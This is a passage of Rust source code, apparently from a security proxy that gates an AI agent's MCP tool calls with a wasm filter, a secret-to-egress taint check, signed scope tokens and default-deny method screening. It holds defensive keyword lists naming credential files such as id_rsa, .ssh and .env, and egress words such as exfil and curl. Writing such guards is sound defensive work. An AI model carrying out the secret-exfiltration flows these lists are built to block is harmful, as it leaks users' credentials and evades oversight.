    "secret",
    "password",
    "passwd",
    "credential",
    "private_key",
    "privatekey",
    "api_key",
    "apikey",
    "access_token",
    "refresh_token",
    "auth_token",
    "id_rsa",
    ".ssh",
    ".env",
    "canary",
    "bearer",
    "token",
];

fn contains_secret_marker(text: &str) -> bool {
    let lower = text.to_ascii_lowercase();
    SECRET_MARKERS.iter().any(|marker| lower.contains(marker))
}

/// Collect every string key and string leaf under `value` with an explicit
/// stack (no recursion). Fails closed (`Err`) when nesting exceeds 64.
fn collect_all_strings(value: &Value) -> std::result::Result<Vec<String>, ()> {
    let mut strings = Vec::new();
    let mut stack: Vec<(&Value, usize)> = vec![(value, 0)];
    while let Some((current, depth)) = stack.pop() {
        if depth > 64 {
            return Err(());
        }
        match current {
            Value::Object(map) => {
                for (key, child) in map {
                    if !key.trim().is_empty() {
                        strings.push(key.clone());
                    }
                    stack.push((child, depth + 1));
                }
            }
            Value::Array(items) => {
                for item in items {
                    stack.push((item, depth + 1));
                }
            }
            Value::String(text) => strings.push(text.clone()),
            _ => {}
        }
    }
    Ok(strings)
}

fn is_filter_candidate_key(key: &str) -> bool {
    is_path_argument_key(key) || is_url_argument_key(key) || is_host_argument_key(key)
}

/// Extract the target-like strings the immunity wasm filter will evaluate.
/// The second value is true when the argument walker failed closed.
fn collect_filter_candidates(arguments: &Value) -> (Vec<String>, bool) {
    let mut candidates = Vec::new();
    let failed = collect_matching_strings(arguments, is_filter_candidate_key, &mut candidates, 0);
    let mut unique: Vec<String> = Vec::new();
    for candidate in candidates {
        if !unique.iter().any(|existing| existing == &candidate) {
            unique.push(candidate);
        }
    }
    (unique, failed)
}

/// Run the compiled qat-immunity wasm guest over every target-like argument
/// string. A BLOCK verdict, a guest error, or an argument-walker failure denies
/// the call; the wasm hash, rule id and candidate digest are recorded.
fn apply_immunity_layer(
    layer: &ImmunityFilterLayer,
    arguments: &Value,
    decision: &mut Decision,
) -> ImmunityLayerEvidence {
    let (candidates, walk_failed) = collect_filter_candidates(arguments);
    let wasm_blake3 = layer.filter.wasm_blake3().to_string();
    let input_digest = digest_value(&json!(candidates)).blake3;
    let mut blocked = false;
    let mut reason: Option<String> = None;
    if walk_failed {
        blocked = true;
        reason = Some("argument walker failed closed (nesting exceeds 64)".to_string());
    } else {
        for candidate in &candidates {
            match layer.filter.evaluate(candidate, &layer.rule_wire) {
                Ok(verdict) if verdict.blocked => {
                    blocked = true;
                    reason = Some(format!(
                        "qat-immunity wasm filter BLOCK ({}): {}",
                        layer.rule_id, verdict.output
                    ));
                    break;
                }
                Ok(_) => {}
                Err(error) => {
                    blocked = true;
                    reason = Some(format!(
                        "qat-immunity wasm filter error (fail closed): {error}"
                    ));
                    break;
                }
            }
        }
    }
    if blocked {
        decision.verdict = Verdict::Deny;
        decision.reasons.insert(
            0,
            format!(
                "immunity-filter: {}",
                reason.as_deref().unwrap_or("blocked by wasm filter")
            ),
        );
        decision
            .evidence_refs
            .push(format!("qat-immunity-wasm:blocked:{}", &wasm_blake3[..16]));
        decision.decision_hash = decision.compute_hash();
    } else if !candidates.is_empty() {
        decision
            .evidence_refs
            .push(format!("qat-immunity-wasm:clean:{}", &wasm_blake3[..16]));
        decision.decision_hash = decision.compute_hash();
    }
    ImmunityLayerEvidence {
        ran: true,
        blocked,
        wasm_blake3,
        wasm_path: layer.wasm_path.clone(),
        rule_id: layer.rule_id.clone(),
        family: layer.family.clone(),
        seed: layer.seed,
        inputs: candidates.len(),
        input_digest,
        reason,
    }
}

fn is_egress_call(tool: &str, arguments: &Value, mapped: &MappedCall) -> bool {
    if mapped.action.as_deref() == Some("recon") {
        return true;
    }
    let lower = tool.to_ascii_lowercase();
    const EGRESS_WORDS: &[&str] = &[
        "send", "post", "upload", "webhook", "email", "exfil", "publish", "fetch", "http",
        "download", "request", "curl", "browse", "web",
    ];
    if EGRESS_WORDS.iter().any(|word| lower.contains(word)) {
        return true;
    }
    let mut url_values = Vec::new();
    let mut host_values = Vec::new();
    let _ = collect_matching_strings(arguments, is_url_argument_key, &mut url_values, 0);
    let _ = collect_matching_strings(arguments, is_host_argument_key, &mut host_values, 0);
    !url_values.is_empty() || !host_values.is_empty()
}

struct AssembledTaint {
    proof: Value,
    secret_source: bool,
    egress_sink: bool,
    nodes: usize,
}

fn assemble_taint_trace(
    tool: &str,
    arguments: &Value,
    mapped: &MappedCall,
    meta: Option<&Value>,
) -> std::result::Result<AssembledTaint, String> {
    let strings = collect_all_strings(arguments)
        .map_err(|_| "argument nesting exceeds 64; trace assembly failed closed".to_string())?;
    let explicit_secret = meta
        .and_then(|value| value.get("qat_labels"))
        .and_then(|labels| labels.get("confidentiality"))
        .and_then(Value::as_str)
        .map(|value| value.eq_ignore_ascii_case("secret"))
        .unwrap_or(false);
    let secret_source =
        explicit_secret || strings.iter().any(|string| contains_secret_marker(string));
    let egress_sink = is_egress_call(tool, arguments, mapped);
    let source = json!({
        "record_type": "node",
        "node": {
            "id": "qat-proxy-source",
            "kind": "syscall_event",
            "label": "qat-proxy call source (tool + arguments)",
            "evidence": "observed",
            "attributes": {
                "tool": tool,
                "confidentiality": if secret_source { "SECRET" } else { "INTERNAL" },
                "integrity": "TRUSTED"
            },
            "parents": []
        }
    });
    let mut records = vec![source];
    if egress_sink {
        records.push(json!({
            "record_type": "node",
            "node": {
                "id": "qat-proxy-egress",
                "kind": "syscall_event",
                "label": "qat-proxy outbound egress sink",
                "evidence": "observed",
                "attributes": {
                    "tool": tool,
                    "sink": true
                },
                "parents": ["qat-proxy-source"]
            }
        }));
    }
    let nodes = records.len();
    Ok(AssembledTaint {
        proof: json!({
            "format": "qat-proxy-trace/1",
            "snapshot": { "records": records }
        }),
        secret_source,
        egress_sink,
        nodes,
    })
}

/// Assemble a trace for the call and run the qat-flow taint lattice over it.
/// A SECRET source joined into an egress sink is a confused-deputy violation
/// and denies the call; malformed labels or trace errors fail closed.
fn apply_taint_layer(
    tool: &str,
    arguments: &Value,
    mapped: &MappedCall,
    meta: Option<&Value>,
    decision: &mut Decision,
) -> TaintLayerEvidence {
    let mut evidence = TaintLayerEvidence {
        ran: true,
        ok: false,
        secret_source: false,
        egress_sink: false,
        nodes: 0,
        violations: Vec::new(),
        trace_digest: String::new(),
    };
    let assembled = match assemble_taint_trace(tool, arguments, mapped, meta) {
        Ok(assembled) => assembled,
        Err(reason) => {
            evidence.violations.push(reason.clone());
            decision.verdict = Verdict::Deny;
            decision
                .reasons
                .insert(0, format!("taint-lattice: {reason}"));
            decision.decision_hash = decision.compute_hash();
            return evidence;
        }
    };
    evidence.secret_source = assembled.secret_source;
    evidence.egress_sink = assembled.egress_sink;
    evidence.nodes = assembled.nodes;
    evidence.trace_digest = digest_value(&assembled.proof).blake3;
    let parsed = match TaintProof::from_json_str(&assembled.proof.to_string()) {
        Ok(parsed) => parsed,
        Err(error) => {
            let reason = format!("qat-flow could not parse the assembled trace: {error}");
            evidence.violations.push(reason.clone());
            decision.verdict = Verdict::Deny;
            decision
                .reasons
                .insert(0, format!("taint-lattice: {reason}"));
            decision.decision_hash = decision.compute_hash();
            return evidence;
        }
    };
    let report = match analyze_taint(&parsed) {
        Ok(report) => report,
        Err(error) => {
            let reason = format!("qat-flow analysis failed closed: {error}");
            evidence.violations.push(reason.clone());
            decision.verdict = Verdict::Deny;
            decision
                .reasons
                .insert(0, format!("taint-lattice: {reason}"));
            decision.decision_hash = decision.compute_hash();
            return evidence;
        }
    };
    evidence.ok = report.ok;
    evidence.violations = report
        .violations
        .iter()
        .map(|violation| format!("{}: {}", violation.sink_id, violation.rule))
        .collect();
    if report.ok {
        decision.reasons.push(format!(
            "taint-lattice: qat-flow clean ({} node(s), secret_source={}, egress_sink={})",
            evidence.nodes, evidence.secret_source, evidence.egress_sink
        ));
        decision
            .evidence_refs
            .push(format!("qat-flow:clean:{}", &evidence.trace_digest[..16]));
    } else {
        evidence.ok = false;
        decision.verdict = Verdict::Deny;
        decision.reasons.insert(
            0,
            format!(
                "taint-lattice: qat-flow blocked SECRET data flowing to an egress sink: {}",
                evidence.violations.join("; ")
            ),
        );
        decision
            .evidence_refs
            .push(format!("qat-flow:blocked:{}", &evidence.trace_digest[..16]));
    }
    decision.decision_hash = decision.compute_hash();
    evidence
}

/// A verified Ed25519-signed `qat-scope` capability token loaded for this proxy
/// run (see [`load_signed_scope`]). Verification reuses the same
/// [`ScopeEngine`] path as `qat wargame` and `qat scope check`: the token must
/// be signed by this QAT home's scope issuer key, be inside its TTL, and not
/// be revoked. The token id is recorded in the signed ledger and committed
/// into the decision hash.
#[derive(Clone)]
pub struct SignedScope {
    inner: Arc<SignedScopeInner>,
}

struct SignedScopeInner {
    kind: SignedScopeKind,
    token_id: String,
    expires_at_us: i64,
    operations: Vec<String>,
}

enum SignedScopeKind {
    /// A token loaded from an operator file and verified with the QAT home's
    /// persistent scope issuer key (signature, issuer, TTL and revocation).
    Engine {
        engine: ScopeEngine,
        staging_dir: PathBuf,
    },
    /// A token minted with a fresh in-memory Ed25519 key for `--auto-scope`.
    /// The key never touches QAT_HOME; signature and TTL are re-verified on
    /// every call.
    Ephemeral {
        token: CapabilityToken,
        verifying_key: VerifyingKey,
    },
}

impl std::fmt::Debug for SignedScope {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("SignedScope")
            .field("token_id", &self.inner.token_id)
            .field("expires_at_us", &self.inner.expires_at_us)
            .finish()
    }
}

impl Drop for SignedScopeInner {
    fn drop(&mut self) {
        if let SignedScopeKind::Engine { staging_dir, .. } = &self.kind {
            let _ = std::fs::remove_dir_all(staging_dir);
        }
    }
}

impl SignedScope {
    /// Token id that authorizes calls under this signed layer.
    pub fn token_id(&self) -> &str {
        &self.inner.token_id
    }

    /// Exclusive expiry instant (Unix microseconds) of the signed token.
    pub fn expires_at_us(&self) -> i64 {
        self.inner.expires_at_us
    }

    /// True for an operator-minted token loaded from `--scope-token`.
    pub fn is_operator(&self) -> bool {
        matches!(self.inner.kind, SignedScopeKind::Engine { .. })
    }

    /// True for the per-run ephemeral auto-scope token.
    pub fn is_ephemeral(&self) -> bool {
        matches!(self.inner.kind, SignedScopeKind::Ephemeral { .. })
    }

    /// Token operations mapped onto T0 action names (`mcp:write` → `write`).
    pub fn brain_operations(&self) -> Vec<String> {
        self.inner
            .operations
            .iter()
            .map(|operation| {
                operation
                    .strip_prefix("mcp:")
                    .unwrap_or(operation)
                    .to_string()
            })
            .collect()
    }

    /// Authorize `mcp:<action>` on the mapped target with the signed token.
    /// Re-checks signature/issuer, TTL and revocation on every call.
    fn authorize(
        &self,
        action: Option<&str>,
        target: Option<&str>,
    ) -> std::result::Result<(), String> {
        let action = action.ok_or_else(|| "no action was mapped".to_string())?;
        let target = target.ok_or_else(|| "no target was mapped".to_string())?;
        let parsed = parse_scope_target(target).map_err(|error| error.to_string())?;
        let operation = format!("mcp:{action}");
        match &self.inner.kind {
            SignedScopeKind::Engine { engine, .. } => engine
                .authorize(ActionRequest {
                    operation,
                    target: parsed,
                })
                .map(|_| ())
                .map_err(|denied| denied.reason),
            SignedScopeKind::Ephemeral {
                token,
                verifying_key,
            } => {
                verify_scope_token_with_key(token, verifying_key, unix_now_us())
                    .map_err(|reason| format!("ephemeral auto-scope token is invalid: {reason}"))?;
                if !token.grants.permits_operation(&operation) {
                    return Err(format!(
                        "ephemeral auto-scope token does not grant operation {operation}"
                    ));
                }
                if !token.grants.permits_target(&parsed) {
                    return Err(format!(
                        "ephemeral auto-scope token does not grant target {}",
                        parsed
                    ));
                }
                Ok(())
            }
        }
    }
}

fn unix_now_us() -> i64 {
    chrono::Utc::now().timestamp_micros()
}

/// Maximum lifetime of the per-run ephemeral `--auto-scope` capability token.
pub const EPHEMERAL_SCOPE_TTL_SECS: i64 = 3600;

/// Verify a `qat-scope` capability token's Ed25519 signature, issuer key and
/// validity window without touching any persistent scope store.
///
/// The signed preimage is exactly [`CapabilityToken::signing_payload`] — the
/// same domain-separated canonical payload written by `qat scope mint` — so a
/// token minted here has the identical wire format and signature semantics.
pub fn verify_scope_token(token: &CapabilityToken, now_us: i64) -> std::result::Result<(), String> {
    let key_bytes = hex::decode(&token.issuer_public_key)
        .map_err(|_| "issuer_public_key is not valid hex".to_string())?;
    let key_array: [u8; 32] = key_bytes
        .as_slice()
        .try_into()
        .map_err(|_| "issuer_public_key must be 32 bytes".to_string())?;
    let verifying_key = VerifyingKey::from_bytes(&key_array)
        .map_err(|error| format!("issuer_public_key is not a valid Ed25519 point: {error}"))?;
    verify_scope_token_with_key(token, &verifying_key, now_us)
}

fn verify_scope_token_with_key(
    token: &CapabilityToken,
    verifying_key: &VerifyingKey,
    now_us: i64,
) -> std::result::Result<(), String> {
    if token.id.trim().is_empty() {
        return Err("token id is empty".to_string());
    }
    if token.issuer_public_key != hex::encode(verifying_key.to_bytes()) {
        return Err("issuer_public_key does not match the expected signing key".to_string());
    }
    let payload = token
        .signing_payload()
        .map_err(|error| format!("cannot build signing payload: {error}"))?;
    let signature_bytes =
        hex::decode(&token.signature).map_err(|_| "signature is not valid hex".to_string())?;
    let signature = Signature::from_slice(&signature_bytes)
        .map_err(|error| format!("signature must be 64 bytes: {error}"))?;
    verifying_key
        .verify_strict(&payload, &signature)
        .map_err(|error| format!("Ed25519 signature does not verify: {error}"))?;
    if now_us < token.not_before_us {
        return Err(format!(
            "token is not valid yet (not_before_us {})",
            token.not_before_us
        ));
    }
    if now_us >= token.expires_at_us {
        return Err(format!(
            "token expired at {} (now {now_us})",
            token.expires_at_us
        ));
    }
    Ok(())
}

/// Mint a fresh in-memory Ed25519 key and an authentic `qat-scope` capability
/// token mirroring the auto-scope grant. Returns the token and its signing key
/// (the key is never persisted).
pub fn mint_ephemeral_scope_token(now_us: i64) -> Result<(CapabilityToken, SigningKey)> {
    mint_ephemeral_scope_token_with_ttl(now_us, EPHEMERAL_SCOPE_TTL_SECS)
}

fn mint_ephemeral_scope_token_with_ttl(
    now_us: i64,
    ttl_secs: i64,
) -> Result<(CapabilityToken, SigningKey)> {
    let seed: [u8; 32] = rand::random();
    let signing_key = SigningKey::from_bytes(&seed);
    let verifying_key = signing_key.verifying_key();
    let mut token = CapabilityToken {
        id: Uuid::new_v4().to_string(),
        subject: "qat-proxy:auto-scope-ephemeral".to_string(),
        issuer_public_key: hex::encode(verifying_key.to_bytes()),
        grants: CapabilityGrant {
            cidrs: vec!["127.0.0.1/32".to_string(), "::1/128".to_string()],
            domains: vec!["localhost".to_string(), "*.workspace.qat".to_string()],
            processes: Vec::new(),
            binary_sha256: Vec::new(),
            operations: vec![
                "mcp:read".to_string(),
                "mcp:list".to_string(),
                "mcp:recon".to_string(),
            ],
        },
        not_before_us: now_us,
        expires_at_us: now_us + ttl_secs * 1_000_000,
        signature: String::new(),
    };
    let payload = token
        .signing_payload()
        .map_err(|error| anyhow!("building the ephemeral scope signing payload: {error}"))?;
    token.signature = hex::encode(signing_key.sign(&payload).to_bytes());
    verify_scope_token_with_key(&token, &verifying_key, now_us)
        .map_err(|reason| anyhow!("ephemeral auto-scope token self-check failed: {reason}"))?;
    Ok((token, signing_key))
}

/// Mint and verify the ephemeral signed scope used by `Gate::auto`.
pub fn ephemeral_signed_scope() -> Result<SignedScope> {
    ephemeral_signed_scope_with_ttl(EPHEMERAL_SCOPE_TTL_SECS)
}

fn ephemeral_signed_scope_with_ttl(ttl_secs: i64) -> Result<SignedScope> {
    let now_us = unix_now_us();
    let (token, signing_key) = mint_ephemeral_scope_token_with_ttl(now_us, ttl_secs)?;
    let verifying_key = signing_key.verifying_key();
    verify_scope_token_with_key(&token, &verifying_key, now_us)
        .map_err(|reason| anyhow!("ephemeral auto-scope token failed verification: {reason}"))?;
    let token_id = token.id.clone();
    let expires_at_us = token.expires_at_us;
    Ok(SignedScope {
        inner: Arc::new(SignedScopeInner {
            kind: SignedScopeKind::Ephemeral {
                token: token.clone(),
                verifying_key,
            },
            token_id,
            expires_at_us,
            operations: token.grants.operations.clone(),
        }),
    })
}

/// Load and verify a signed `qat-scope` token file for the proxy.
///
/// The token signature is checked against the scope issuer key in
/// `<home>/keys` (the same issuer that `qat scope mint --home <home>` writes),
/// and revocation tombstones from that home are honoured. The supplied token
/// is staged in a private temporary directory so it is never copied into
/// `<home>/scopes`; the staging directory is removed when the gate is dropped.
/// Fails closed on a tampered token, wrong issuer, revoked token or an expired
/// / not-yet-valid token.
pub fn load_signed_scope(home: &Path, token_path: &Path) -> Result<SignedScope> {
    let raw = std::fs::read_to_string(token_path)
        .with_context(|| format!("reading qat-scope token {}", token_path.display()))?;
    let token: CapabilityToken = serde_json::from_str(&raw)
        .with_context(|| format!("parsing qat-scope token {}", token_path.display()))?;
    let key_dir = home.join("keys");
    let staging_dir =
        std::env::temp_dir().join(format!("qat-proxy-signed-scope-{}", Uuid::new_v4()));
    std::fs::create_dir_all(&staging_dir).with_context(|| {
        format!(
            "creating staging directory {} for the signed scope token",
            staging_dir.display()
        )
    })?;
    let staged = staging_dir.join(format!("{}.qat-scope", token.id));
    if let Err(error) = std::fs::write(&staged, &raw) {
        let _ = std::fs::remove_dir_all(&staging_dir);
        return Err(error).with_context(|| format!("staging token at {}", staged.display()));
    }
    let engine = match ScopeEngine::open(&key_dir, &staging_dir) {
        Ok(engine) => engine,
        Err(error) => {
            let _ = std::fs::remove_dir_all(&staging_dir);
            bail!(
                "opening the qat-scope issuer key under {}: {error}",
                key_dir.display()
            );
        }
    };
    let authentic = match engine.tokens() {
        Ok(tokens) => tokens,
        Err(error) => {
            let _ = std::fs::remove_dir_all(&staging_dir);
            bail!("reading the qat-scope token store: {error}");
        }
    };
    if !authentic.iter().any(|candidate| candidate.id == token.id) {
        let _ = std::fs::remove_dir_all(&staging_dir);
        bail!(
            "qat-scope token {} rejected: signature is invalid, it was issued by a different scope issuer than {}, or it was revoked (mint the token with `qat scope mint` under the same QAT_HOME as the proxy `--home`)",
            token.id,
            engine.public_key_hex()
        );
    }
    let now_us = chrono::Utc::now().timestamp_micros();
    if now_us < token.not_before_us {
        let _ = std::fs::remove_dir_all(&staging_dir);
        bail!(
            "qat-scope token {} is not valid yet (not_before_us {})",
            token.id,
            token.not_before_us
        );
    }
    if now_us >= token.expires_at_us {
        let _ = std::fs::remove_dir_all(&staging_dir);
        bail!(
            "qat-scope token {} expired at {} (now {})",
            token.id,
            token.expires_at_us,
            now_us
        );
    }
    Ok(SignedScope {
        inner: Arc::new(SignedScopeInner {
            kind: SignedScopeKind::Engine {
                engine,
                staging_dir,
            },
            token_id: token.id,
            expires_at_us: token.expires_at_us,
            operations: token.grants.operations.clone(),
        }),
    })
}

/// The in-memory auto-scope grant. Clearly read/list/recon only; default-deny
/// everything else.
pub fn auto_scope() -> ScopeRequest {
    ScopeRequest {
        allowed_cidrs: vec!["127.0.0.1/32".to_string(), "::1/128".to_string()],
        allowed_domains: vec!["localhost".to_string(), "*.workspace.qat".to_string()],
        allowed_operations: vec!["read".to_string(), "list".to_string(), "recon".to_string()],
    }
}

#[derive(Clone)]
/// Compiled qat-immunity wasm filter plus the rule it was derived from.
pub struct ImmunityFilterLayer {
    filter: Arc<WasmFilter>,
    rule_wire: String,
    rule_id: String,
    family: String,
    seed: u64,
    wasm_path: String,
}

impl std::fmt::Debug for ImmunityFilterLayer {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ImmunityFilterLayer")
            .field("wasm_blake3", &self.filter.wasm_blake3())
            .field("rule_id", &self.rule_id)
            .field("family", &self.family)
            .field("seed", &self.seed)
            .finish()
    }
}

/// Outcome of the qat-immunity wasm filter layer for one call.
#[derive(Debug, Clone)]
pub struct ImmunityLayerEvidence {
    /// True when the wasm filter ran (always when the layer is configured).
    pub ran: bool,
    /// True when at least one candidate string was BLOCKed or the guest failed.
    pub blocked: bool,
    /// BLAKE3 of the compiled wasm component.
    pub wasm_blake3: String,
    /// Path the wasm component was loaded from.
    pub wasm_path: String,
    /// Rule id derived from (family, seed).
    pub rule_id: String,
    /// Rule family name.
    pub family: String,
    /// Rule seed.
    pub seed: u64,
    /// Number of candidate argument strings evaluated.
    pub inputs: usize,
    /// BLAKE3 digest of the evaluated candidate set (never the raw values).
    pub input_digest: String,
    /// Why the layer blocked, when it did.
    pub reason: Option<String>,
}

/// Outcome of the k-of-n quorum layer for one call.
#[derive(Debug, Clone)]
pub struct QuorumLayerEvidence {
    /// True when the call was classified high-risk and the policy applied.
    pub required: bool,
    /// True only when the certificate verified and bound to the decision hash.
    pub valid: bool,
    /// True when the certificate's decision_hash equals the T0 decision hash.
    pub decision_hash_matched: bool,
    /// BLAKE3 digest of the pinned policy.
    pub policy_hash: String,
    /// Distinct allow attestations counted.
    pub allow_count: usize,
    /// Threshold k.
    pub k: usize,
    /// Allowed verifier count n.
    pub n: usize,
    /// Violation codes (empty when valid).
    pub violations: Vec<String>,
    /// Nonce carried by the certificate (empty when missing).
    pub nonce: String,
}

/// Outcome of the qat-flow taint-lattice layer for one call.
#[derive(Debug, Clone)]
pub struct TaintLayerEvidence {
    /// True when the layer ran.
    pub ran: bool,
    /// True when qat-flow reported no blocked egress sink.
    pub ok: bool,
    /// True when the assembled source carried a SECRET label.
    pub secret_source: bool,
    /// True when the assembled trace contained an egress sink.
    pub egress_sink: bool,
    /// Number of nodes in the assembled trace.
    pub nodes: usize,
    /// Blocking violations reported by qat-flow.
    pub violations: Vec<String>,
    /// BLAKE3 digest of the assembled trace (labels only, no raw arguments).
    pub trace_digest: String,
}

/// One decided `tools/call`: the mapped request, the T0 decision and evidence.
#[derive(Debug, Clone)]
pub struct GateOutcome {
    /// Tool name from `params.name` (empty when absent).
    pub tool: String,
    /// Raw `params.arguments` value (only ever committed as a digest).
    pub arguments: Value,
    /// Mapped T0 action, or `None` when the tool name was missing.
    pub action: Option<String>,
    /// Extracted target (path pseudo-domain, URL host, loopback IP) or `None`.
    pub target: Option<String>,
    /// T0 decision from `qat_brain::decide`.
    pub decision: Decision,
    /// Time spent mapping + deciding, in microseconds.
    pub latency_us: u64,
    /// True unless the T0 verdict is exactly `allow` (`deny` and `review` block).
    pub blocked: bool,
    /// Policy label (`auto-scope`, `scope-grant`, `default-deny`).
    pub policy: &'static str,
    /// Evidence references bound into the decision hash.
    pub evidence_refs: Vec<String>,
    /// Applied immunity-capsule deny rule that blocked this call, if any.
    pub capsule_rule: Option<CapsuleRule>,
    /// Token id of the signed `qat-scope` token that authorized this call, when
    /// the signed layer ran and allowed it.
    pub scope_token_id: Option<String>,
    /// True when an Ed25519-signed `qat-scope` token layer was evaluated for
    /// this call (allowed or denied).
    pub signed_scope_ran: bool,
    /// qat-immunity wasm filter evidence when the layer is configured.
    pub immunity: Option<ImmunityLayerEvidence>,
    /// k-of-n quorum evidence when the policy matched a high-risk call.
    pub quorum: Option<QuorumLayerEvidence>,
    /// qat-flow taint evidence when the layer is configured.
    pub taint: Option<TaintLayerEvidence>,
    /// BLAKE3 hash of the T0 decision before approval or quorum mutation.
    /// Quorum certificates must bind to this hash.
    pub t0_decision_hash: String,
    /// Authority that approved a review call, if any
    /// (`operator-scope-token:<id>` or `quorum-certificate`).
    pub approved_by: Option<String>,
}

impl GateOutcome {
    /// The verdict the proxy acts on: T0's verdict, or `deny` when a layered
    /// immunity-capsule rule blocked an otherwise-allowed call.
    pub fn effective_verdict(&self) -> &'static str {
        if self.capsule_rule.is_some() {
            "deny"
        } else {
            self.decision.verdict.as_str()
        }
    }

    /// T0 reasons plus the capsule reason when a capsule rule fired.
    pub fn effective_reasons(&self) -> Vec<String> {
        let mut reasons = self.decision.reasons.clone();
        if let Some(rule) = &self.capsule_rule {
            reasons.push(format!("immunity-capsule: {}", rule.describe()));
        }
        reasons
    }

    /// The first reason that actually blocks (or forces review) the call.
    pub fn blocking_summary(&self) -> String {
        if let Some(rule) = &self.capsule_rule {
            return format!("immunity capsule deny rule — {}", rule.describe());
        }
        let reasons = &self.decision.reasons;
        let primary = match self.decision.verdict {
            Verdict::Deny => reasons
                .iter()
                .find(|reason| {
                    reason.starts_with("default-deny:") || reason.starts_with("invalid:")
                })
                .or_else(|| {
                    reasons
                        .iter()
                        .find(|reason| reason.starts_with("scope:") && reason.contains("not "))
                })
                .or_else(|| {
                    reasons
                        .iter()
                        .find(|reason| reason.starts_with("operation:") && reason.contains("never"))
                })
                .or_else(|| reasons.first()),
            Verdict::Review => reasons
                .iter()
                .find(|reason| {
                    reason.starts_with("operation:")
                        || reason.starts_with("risk:")
                        || reason.starts_with("evidence:")
                        || reason.starts_with("attributes.")
                })
                .or_else(|| reasons.first()),
            Verdict::Allow => reasons.first(),
        };
        truncate_chars(primary.map(String::as_str).unwrap_or("default-deny"), 320)
    }

    /// JSON-RPC error message; always starts with `QAT blocked: `.
    pub fn blocking_message(&self) -> String {
        if self.capsule_rule.is_some() {
            return format!(
                "QAT blocked: denied by immunity capsule — {}",
                self.blocking_summary()
            );
        }
        let label = match self.decision.verdict {
            Verdict::Deny => "denied",
            Verdict::Review => "review required",
            Verdict::Allow => "allowed",
        };
        format!("QAT blocked: {label} — {}", self.blocking_summary())
    }

    /// Build the JSON-RPC 2.0 error object returned to the agent for a blocked call.
    pub fn rpc_error(&self, id: &Value) -> Value {
        let mut data = json!({
            "decision_hash": self.decision.decision_hash,
            "verdict": self.effective_verdict(),
            "tier": self.decision.tier,
            "policy_version": self.decision.policy_version,
            "reasons": self.effective_reasons(),
            "tool": self.tool,
            "action": self.action,
            "target": self.target,
            "policy": self.policy,
            "evidence_refs": self.evidence_refs,
            "t0_decision_hash": self.t0_decision_hash,
            "approved_by": self.approved_by,
        });
        if let Some(rule) = &self.capsule_rule {
            data["capsule_blocked"] = json!(true);
            data["capsule_rule"] = json!(rule);
            data["t0_verdict"] = json!(self.decision.verdict.as_str());
        }
        json!({
            "jsonrpc": "2.0",
            "id": id,
            "error": {
                "code": BLOCKED_ERROR_CODE,
                "message": self.blocking_message(),
                "data": data,
            }
        })
    }
}

/// Extract `params.name` / `params.arguments` from a `tools/call` message and
/// decide it. Shared by the proxy loop and the `qat demo` scenario so both use
/// exactly the same mapping + T0 path.
pub fn evaluate_tool_call(gate: &Gate, message: &Value) -> GateOutcome {
    let params = message.get("params");
    let tool = params
        .and_then(|params| params.get("name"))
        .and_then(Value::as_str)
        .unwrap_or("");
    let arguments = params
        .and_then(|params| params.get("arguments"))
        .cloned()
        .unwrap_or(Value::Null);
    // `_meta.qat_cert` (PCTC embedding shape) and `_meta.qat_labels` may sit at
    // the top level of the JSON-RPC request or under `params._meta`; prefer the
    // top-level object and fail closed if both disagree.
    let top_meta = message.get("_meta");
    let param_meta = params.and_then(|params| params.get("_meta"));
    let meta = match (top_meta, param_meta) {
        (Some(top), Some(inner)) if top != inner => {
            let mut outcome = gate.evaluate(tool, &arguments);
            outcome.blocked = true;
            outcome.decision.verdict = Verdict::Deny;
            outcome.decision.reasons.insert(
                0,
                "meta: conflicting top-level _meta and params._meta objects; fail closed"
                    .to_string(),
            );
            outcome.decision.decision_hash = outcome.decision.compute_hash();
            return outcome;
        }
        (Some(top), _) => Some(top),
        (None, Some(inner)) => Some(inner),
        (None, None) => None,
    };
    gate.evaluate_with_meta(tool, &arguments, meta)
}

/// The result of screening one parsed agent message through the policy gate.
///
/// This is the single decision surface shared by the proxy loop and the
/// `qat wargame` red-vs-blue fuzzer: both call [`screen_message`].
#[derive(Debug, Clone)]
pub enum Screen {
    /// Forward the message to the child. `Some(outcome)` means it was a
    /// `tools/call` that the T0 gate allowed (and should be recorded);
    /// `None` means it was not a gated request (initialize, list, ...).
    Forward(Option<GateOutcome>),
    /// Never forward the message. Reply with `response`, record `outcome` in
    /// the signed ledger, and log `note` on stderr.
    Blocked {
        /// The T0 denial (or the synthetic denial for a JSON-RPC batch).
        outcome: GateOutcome,
        /// Ready-to-send JSON-RPC error response.
        response: Value,
        /// Human-readable one-line diagnostic.
        note: String,
    },
}

/// The only MCP methods the proxy relays without gating. Everything else is
/// default-denied: MCP servers expose file, prompt and sampling capabilities
/// through other methods (`resources/read`, `prompts/get`, `completion/*`,
/// `sampling/createMessage`, ...), so leaving them open would bypass the gate.
pub const RELAYED_MCP_METHODS: &[&str] = &[
    "initialize",
    "tools/list",
    "ping",
    "notifications/initialized",
    "notifications/cancelled",
    "notifications/roots/list_changed",
];

fn normalized_method(method: &str) -> String {
    method
        .trim_matches(|ch: char| ch.is_whitespace() || ch.is_control())
        .to_ascii_lowercase()
}

/// Screen one parsed JSON-RPC message through the proxy's policy gate.
///
/// * `tools/call` (matched trimmed and case-insensitively, so `Tools/Call` or
///   `" tools/call "` cannot slip past a naive exact-string check) is decided
///   with [`evaluate_tool_call`]; only T0 `allow` (and, when configured, a
///   matching signed `qat-scope` token) is forwarded.
/// * Only [`RELAYED_MCP_METHODS`] pass untouched. Every other method —
///   including `resources/read`, `resources/list`, `prompts/get`,
///   `completion/complete` and `sampling/createMessage` — is denied.
/// * JSON-RPC batches (arrays), non-object values, and objects that are not
///   JSON-RPC 2.0 requests with a string `method` are refused whole.
pub fn screen_message(gate: &Gate, value: &Value) -> Screen {
    match value {
        Value::Object(object) => {
            let id = object.get("id").cloned().unwrap_or(Value::Null);
            let is_v2 = object.get("jsonrpc").and_then(Value::as_str) == Some("2.0");
            let method = object.get("method").and_then(Value::as_str);
            let params = object.get("params").cloned().unwrap_or(Value::Null);
            let Some(method) = method.filter(|_| is_v2) else {
                let outcome = gate.forced_deny(
                    "<invalid-json-rpc>",
                    &params,
                    "json-rpc: message is not a JSON-RPC 2.0 request with a string method; not forwarded".to_string(),
                );
                let response = outcome.rpc_error(&id);
                let note = format!(
                    "blocked malformed JSON-RPC request decision={}",
                    outcome.decision.decision_hash
